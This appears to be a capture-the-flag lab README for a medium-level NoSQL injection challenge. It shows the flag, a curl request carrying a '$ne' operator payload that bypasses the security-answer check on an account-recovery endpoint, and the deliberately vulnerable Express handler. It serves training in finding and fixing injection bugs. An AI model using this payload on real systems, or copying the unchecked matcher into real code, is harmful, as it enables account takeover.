# NoSQL Injection — Medium

**Category:** 06-injection
**Flag:** `FLAG{nosql_injection_medium_ok}`

## Objective

Login is fixed — both fields must be strings now. There's also an
account-recovery flow.

## Run

```bash
./run.sh   # port 14202
```

## Curl

```bash
curl -s -X POST http://localhost:14202/api/account/recover \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","securityAnswer":{"$ne":null}}'
```

## The Bug

```js
app.post('/api/account/recover', (req, res) => {
  const { username, securityAnswer } = req.body || {};   // 🚨 no type check at all
  const user = users.find((u) => matchOperator(u.username, username) && matchOperator(u.securityAnswer, securityAnswer));
```

Same underlying document matcher as the (now-fixed) login endpoint,
reused by a newer feature that never got the same input validation.
Fixing the first place a bug is found doesn't fix the bug — it fixes
that one call site.
